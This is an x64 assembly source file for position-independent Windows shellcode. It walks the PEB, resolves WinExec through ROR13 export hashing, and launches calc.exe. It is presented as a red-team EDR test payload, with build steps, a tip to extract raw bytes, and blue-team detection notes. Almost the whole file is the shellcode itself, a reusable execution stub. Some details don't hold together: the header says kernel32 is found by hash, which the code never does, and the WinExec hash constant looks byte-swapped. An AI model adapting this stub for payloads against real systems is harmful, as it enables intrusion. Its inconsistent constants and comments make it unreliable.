; demo_calc_x64.asm — Position-Independent Shellcode (x64)
;
; Technique: PEB walk → ROR13 hash-based export resolution → WinExec("calc.exe")
;
; This is the canonical EDR validation payload used in every red team lab.
; The technique is position-independent: no hardcoded addresses, no imports.
;
; How it works:
;   1. Walk PEB (gs:[0x60]) → PEB_LDR_DATA → InMemoryOrderModuleList
;   2. Find kernel32.dll by DLL name hash (ROR13)
;   3. Walk kernel32 export table to find WinExec by ROR13 hash
;   4. Call WinExec("calc.exe", SW_SHOW)
;
; Build:
;   ml64 /c demo_calc_x64.asm /Fo demo_calc_x64.obj
;   link /subsystem:console /entry:main demo_calc_x64.obj
;
; Or extract raw bytes after assembly for use as a flat binary.
;
; Detection notes for Blue Team:
;   - gs:[0x60] access inside non-PE-mapped memory → high fidelity signal
;   - ROR13 hash loop is a known shellcode primitive (Yara rules exist)
;   - WinExec from shellcode (not IAT) → CreateProcess event with no parent module
;   - calc.exe spawned from a non-standard parent → PPID anomaly

.code

; ROR13 hash constants (compute offline with: python3 -c "import ror13")
; kernel32.dll hash = 0x6A4ABC5B
; WinExec hash     = 0x98FE8A0E

main PROC
    ; ---- stack alignment ----
    cld
    sub     rsp, 28h            ; shadow space + alignment to 16

    ; ---- find kernel32 via PEB ----
    xor     rdx, rdx
    mov     rdx, gs:[rdx+60h]   ; RDX = PEB
    mov     rdx, [rdx+18h]      ; RDX = PEB->Ldr
    mov     rdx, [rdx+20h]      ; RDX = Ldr->InMemoryOrderModuleList.Flink
                                 ;        (first entry = current image)
    mov     rdx, [rdx]          ; skip current image (step to next)
    mov     rdx, [rdx]          ; skip ntdll.dll (second entry)
                                 ; RDX now points to kernel32.dll LIST_ENTRY

    ; DllBase is at LIST_ENTRY offset 0x20 (InMemoryOrderLinks adjust -0x10)
    mov     rsi, [rdx+20h]      ; RSI = kernel32.dll base

    ; ---- parse kernel32 export table ----
    xor     rcx, rcx
    mov     ecx, [rsi+3Ch]      ; RVA of PE header
    add     rcx, rsi            ; VA of PE header
    ; IMAGE_OPTIONAL_HEADER64: ExportDirectory is at OptionalHeader + 0x70
    ; PE header + 0x18 = OptionalHeader; OptionalHeader + 0x70 = DataDirectory[0]
    mov     eax, [rcx+88h]      ; RVA of export directory
    add     rax, rsi            ; VA of IMAGE_EXPORT_DIRECTORY

    mov     ecx, [rax+18h]      ; NumberOfNames
    mov     r8d, [rax+20h]
    add     r8, rsi             ; VA of AddressOfNames array
    mov     r9d, [rax+24h]
    add     r9, rsi             ; VA of AddressOfNameOrdinals array
    mov     r10d, [rax+1Ch]
    add     r10, rsi            ; VA of AddressOfFunctions array

search_loop:
    test    ecx, ecx
    jz      not_found
    dec     ecx

    ; compute ROR13 hash of current export name
    mov     edi, [r8 + rcx*4]
    add     rdi, rsi            ; VA of name string
    xor     eax, eax
hash_loop:
    movsx   edx, byte ptr [rdi]
    test    edx, edx
    jz      hash_done
    ror     eax, 13
    add     eax, edx
    inc     rdi
    jmp     hash_loop
hash_done:
    ; check against WinExec hash 0x98FE8A0E
    cmp     eax, 098FE8A0Eh
    jne     search_loop

    ; found — resolve function VA
    movzx   eax, word ptr [r9 + rcx*2]  ; ordinal
    mov     eax, [r10 + rax*4]          ; RVA of function
    add     rax, rsi                     ; VA of WinExec

    ; ---- call WinExec("calc.exe", SW_SHOW=1) ----
    lea     rcx, [rip + calc_str]       ; lpCmdLine
    mov     rdx, 1                      ; uCmdShow = SW_SHOW
    call    rax                         ; WinExec(lpCmdLine, uCmdShow)

    add     rsp, 28h
    ret

not_found:
    add     rsp, 28h
    ret

calc_str:
    db  "calc.exe", 0

main ENDP
END
